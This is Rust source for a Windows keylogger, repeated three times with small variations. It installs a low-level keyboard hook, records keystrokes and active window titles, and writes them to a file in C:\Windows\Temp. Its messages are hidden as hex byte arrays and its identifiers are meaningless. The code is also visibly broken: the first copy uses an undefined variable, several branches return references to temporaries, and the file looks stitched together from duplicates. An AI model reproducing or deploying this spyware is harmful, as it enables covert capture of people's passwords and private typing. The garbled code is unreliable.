use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    WH_KEYBOARD_LL, SetWindowsHookExW, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, VK_LSHIFT,
    VK_RSHIFT, VK_CAPITAL,
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut x3: winapi::shared::windef::HHOOK = null_mut();

unsafe extern "system" fn x4(c1: i32, c2: WPARAM, c3: LPARAM) -> LRESULT {
    if c1 == HC_ACTION {
        let c4 = &*(c3 as *const KBDLLHOOKSTRUCT);
        if c2 == WM_KEYDOWN as usize || c2 == WM_SYSKEYDOWN as usize {
            let c5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let c6 = GetForegroundWindow();
            if c6 != x2 {
                x2 = c6;
                let mut c7 = vec![0u16; 256];
                GetWindowTextW(c6, c7.as_mut_ptr(), 256);
                let c8 = String::from_utf16_lossy(&c7);
                let c9 = [0x0A, 0x0A, 0x5B, 0x57, 0x69, 0x6E, 0x64, 0x6F, 0x77, 0x3A, 0x20]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                let c10 = [0x5D, 0x0A]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                x5(&format!("{}{}{}", c9, c8.trim_end_matches('\0'), c10));
            }
            let c11 = match p.vkCode as i32 {
                0x41..=0x5A => {
                    let c12 = ((p.vkCode as u8 - 0x41 + b'a') as char).to_string();
                    let c13 = ((p.vkCode as u8 - 0x41 + b'A') as char).to_string();
                    if c5 { if x1 { c13.as_str() } else { c12.as_str() } } else { if x1 { c13.as_str() } else { c12.as_str() } }
                },
                0x70..=0x87 => {
                    let c14 = [0x5B, 0x46, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>();
                    let c15 = (p.vkCode as u8 - 0x70 + 1).to_string();
                    format!("{}{}", c14, c15).as_str()
                },
                0x30..=0x39 => {
                    let c16 = [b'!', b'@', b'#', b'$', b'%', b'^', b'&', b'*', b'(', b')'];
                    let c17 = (p.vkCode as u8 - 0x30) as usize;
                    if x1 { c16[c17] as char } else { (c17 as u8 + b'0') as char }.to_string().as_str()
                },
                VK_LSHIFT | VK_RSHIFT => {
                    x1 = true;
                    [0x5B, 0x53, 0x48, 0x49, 0x46, 0x54, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>()
                        .as_str()
                },
                _ => [0x5B, 0x85, 0x78, 0x5D]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>()
                    .as_str(),
            };
            x5(c11);
        }
        if c2 == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            x1 = false;
        }
    }
    CallNextHookEx(x3, c1, c2, c3)
}

fn x5(c18: &str) {
    if let Ok(mut c19) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        writeln!(c19, "{}", c18).unwrap();
    }
}

unsafe fn x6() {
    UnhookWindowsHookEx(x3);
}

fn main() {
    unsafe {
        let c20 = [0x5B, 0x2A, 0x5D, 0x20, 0x4C, 0x6F, 0x67, 0x67, 0x65, 0x72, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c20);
        let c21 = GetModuleHandleW(null_mut());
        if c21.is_null() {
            let c22 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x67, 0x65, 0x74, 0x20, 0x6D, 0x6F, 0x64, 0x75, 0x6C, 0x65, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c22);
            return;
        }
        x3 = SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(x4),
            c21,
            0,
        );
        if x3.is_null() {
            let c23 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x73, 0x65, 0x74, 0x20, 0x68, 0x6F, 0x6F, 0x6B]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c23);
            return;
        }
        let c24 = [0x5B, 0x2A, 0x5D, 0x20, 0x4B, 0x65, 0x79, 0x43, 0x61, 0x70, 0x74, 0x75, 0x72, 0x65, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65, 0x72, 0x20, 0x73, 0x65, 0x74]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c24);
        let mut c25 = std::mem::zeroed();
        while GetMessageW(&mut c25, null_mut(), 0, 0) > 0 {
            TranslateMessage(&c25);
            DispatchMessageW(&c25);
        }
        x6();
    }
}use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    WH_KEYBOARD_LL, SetWindowsHookExW, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, VK_LSHIFT,
    VK_RSHIFT, VK_CAPITAL,
};

static mut x1: bool = false;
static mut x2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut x3: winapi::shared::windef::HHOOK = null_mut();

unsafe extern "system" fn x4(c1: i32, c2: WPARAM, c3: LPARAM) -> LRESULT {
    if c1 == HC_ACTION {
        let p = &*(c3 as *const KBDLLHOOKSTRUCT);
        if c2 == WM_KEYDOWN as usize || c2 == WM_SYSKEYDOWN as usize {
            let c5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let c6 = GetForegroundWindow();
            if c6 != x2 {
                x2 = c6;
                let mut c7 = vec![0u16; 256];
                GetWindowTextW(c6, c7.as_mut_ptr(), 256);
                let c8 = String::from_utf16_lossy(&c7);
                let c9 = [0x0A, 0x0A, 0x5B, 0x57, 0x69, 0x6E, 0x64, 0x6F, 0x77, 0x3A, 0x20]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                let c10 = [0x5D, 0x0A]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                x5(&format!("{}{}{}", c9, c8.trim_end_matches('\0'), c10));
            }
            let c11 = match p.vkCode as i32 {
                0x41..=0x5A => {
                    let c12 = ((p.vkCode as u8 - 0x41 + b'a') as char).to_string();
                    let c13 = ((p.vkCode as u8 - 0x41 + b'A') as char).to_string();
                    if c5 { if x1 { c13.as_str() } else { c12.as_str() } } else { if x1 { c13.as_str() } else { c12.as_str() } }
                },
                0x70..=0x87 => {
                    let c14 = [0x5B, 0x46, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>();
                    let c15 = (p.vkCode as u8 - 0x70 + 1).to_string();
                    format!("{}{}", c14, c15).as_str()
                },
                0x30..=0x39 => {
                    let c16 = [b'!', b'@', b'#', b'$', b'%', b'^', b'&', b'*', b'(', b')'];
                    let c17 = (p.vkCode as u8 - 0x30) as usize;
                    if x1 { c16[c17] as char } else { (c17 as u8 + b'0') as char }.to_string().as_str()
                },
                VK_LSHIFT | VK_RSHIFT => {
                    x1 = true;
                    [0x5B, 0x53, 0x48, 0x49, 0x46, 0x54, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>()
                        .as_str()
                },
                _ => [0x5B, 0x85, 0x78, 0x5D]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>()
                    .as_str(),
            };
            x5(c11);
        }
        if c2 == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            x1 = false;
        }
    }
    CallNextHookEx(x3, c1, c2, c3)
}

fn x5(c18: &str) {
    if let Ok(mut c19) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        writeln!(c19, "{}", c18).unwrap();
    }
}

unsafe fn x6() {
    UnhookWindowsHookEx(x3);
}

fn main() {
    unsafe {
        let c20 = [0x5B, 0x2A, 0x5D, 0x20, 0x4C, 0x6F, 0x67, 0x67, 0x65, 0x72, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c20);
        let c21 = GetModuleHandleW(null_mut());
        if c21.is_null() {
            let c22 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x67, 0x65, 0x74, 0x20, 0x6D, 0x6F, 0x64, 0x75, 0x6C, 0x65, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c22);
            return;
        }
        x3 = SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(x4),
            c21,
            0,
        );
        if x3.is_null() {
            let c23 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x73, 0x65, 0x74, 0x20, 0x68, 0x6F, 0x6F, 0x6B]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c23);
            return;
        }
        let c24 = [0x5B, 0x2A, 0x5D, 0x20, 0x4B, 0x65, 0x79, 0x43, 0x61, 0x70, 0x74, 0x75, 0x72, 0x65, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65, 0x72, 0x20, 0x73, 0x65, 0x74]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c24);
        let mut c25 = std::mem::zeroed();
        while GetMessageW(&mut c25, null_mut(), 0, 0) > 0 {
            TranslateMessage(&c25);
            DispatchMessageW(&c25);
        }
        x6();
    }
}use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW,
    GetWindowTextW, TranslateMessage, UnhookWindowsHookEx, HC_ACTION, KBDLLHOOKSTRUCT,
    WH_KEYBOARD_LL, SetWindowsHookExW, WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, VK_LSHIFT,
    VK_RSHIFT, VK_CAPITAL,
};

static mut y1: bool = false;
static mut y2: *mut winapi::shared::windef::HWND__ = null_mut();
static mut y3: winapi::shared::windef::HHOOK = null_mut();

unsafe extern "system" fn y4(c1: i32, c2: WPARAM, c3: LPARAM) -> LRESULT {
    if c1 == HC_ACTION {
        let p = &*(c3 as *const KBDLLHOOKSTRUCT);
        if c2 == WM_KEYDOWN as usize || c2 == WM_SYSKEYDOWN as usize {
            let c5 = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let c6 = GetForegroundWindow();
            if c6 != y2 {
                y2 = c6;
                let mut c7 = vec![0u16; 256];
                GetWindowTextW(c6, c7.as_mut_ptr(), 256);
                let c8 = String::from_utf16_lossy(&c7);
                let c9 = [0x0A, 0x0A, 0x5B, 0x57, 0x69, 0x6E, 0x64, 0x6F, 0x77, 0x3A, 0x20]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                let c10 = [0x5D, 0x0A]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>();
                y5(&format!("{}{}{}", c9, c8.trim_end_matches('\0'), c10));
            }
            let c11 = match p.vkCode as i32 {
                0x41..=0x5A => {
                    let c12 = ((p.vkCode as u8 - 0x41 + b'a') as char).to_string();
                    let c13 = ((p.vkCode as u8 - 0x41 + b'A') as char).to_string();
                    if c5 { if y1 { c13.as_str() } else { c12.as_str() } } else { if y1 { c13.as_str() } else { c12.as_str() } }
                },
                0x70..=0x87 => {
                    let c14 = [0x5B, 0x46, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>();
                    let c15 = (p.vkCode as u8 - 0x70 + 1).to_string();
                    format!("{}{}", c14, c15).as_str()
                },
                0x30..=0x39 => {
                    let c16 = [b'!', b'@', b'#', b'$', b'%', b'^', b'&', b'*', b'(', b')'];
                    let c17 = (p.vkCode as u8 - 0x30) as usize;
                    if y1 { c16[c17] as char } else { (c17 as u8 + b'0') as char }.to_string().as_str()
                },
                VK_LSHIFT | VK_RSHIFT => {
                    y1 = true;
                    [0x5B, 0x53, 0x48, 0x49, 0x46, 0x54, 0x5D]
                        .iter()
                        .map(|&x| x as char)
                        .collect::<String>()
                        .as_str()
                },
                _ => [0x5B, 0x85, 0x78, 0x5D]
                    .iter()
                    .map(|&x| x as char)
                    .collect::<String>()
                    .as_str(),
            };
            y5(c11);
        }
        if c2 == WM_KEYUP as usize && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32) {
            y1 = false;
        }
    }
    CallNextHookEx(y3, c1, c2, c3)
}

fn y5(c18: &str) {
    if let Ok(mut c19) = OpenOptions::new().create(true).append(true).open("C:\\Windows\\Temp\\log.txt") {
        writeln!(c19, "{}", c18).unwrap();
    }
}

unsafe fn y6() {
    UnhookWindowsHookEx(y3);
}

fn main() {
    unsafe {
        let c20 = [0x5B, 0x2A, 0x5D, 0x20, 0x4C, 0x6F, 0x67, 0x67, 0x65, 0x72, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c20);
        let c21 = GetModuleHandleW(null_mut());
        if c21.is_null() {
            let c22 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x67, 0x65, 0x74, 0x20, 0x6D, 0x6F, 0x64, 0x75, 0x6C, 0x65, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c22);
            return;
        }
        y3 = SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(y4),
            c21,
            0,
        );
        if y3.is_null() {
            let c23 = [0x46, 0x61, 0x69, 0x6C, 0x65, 0x64, 0x20, 0x74, 0x6F, 0x20, 0x73, 0x65, 0x74, 0x20, 0x68, 0x6F, 0x6F, 0x6B]
                .iter()
                .map(|&x| x as char)
                .collect::<String>();
            println!("{}", c23);
            return;
        }
        let c24 = [0x5B, 0x2A, 0x5D, 0x20, 0x4B, 0x65, 0x79, 0x43, 0x61, 0x70, 0x74, 0x75, 0x72, 0x65, 0x20, 0x73, 0x74, 0x61, 0x72, 0x74, 0x65, 0x64, 0x20, 0x68, 0x61, 0x6E, 0x64, 0x6C, 0x65, 0x72, 0x20, 0x73, 0x65, 0x74]
            .iter()
            .map(|&x| x as char)
            .collect::<String>();
        println!("{}", c24);
        let mut c25 = std::mem::zeroed();
        while GetMessageW(&mut c25, null_mut(), 0, 0) > 0 {
            TranslateMessage(&c25);
            DispatchMessageW(&c25);
        }
        y6();
    }
}
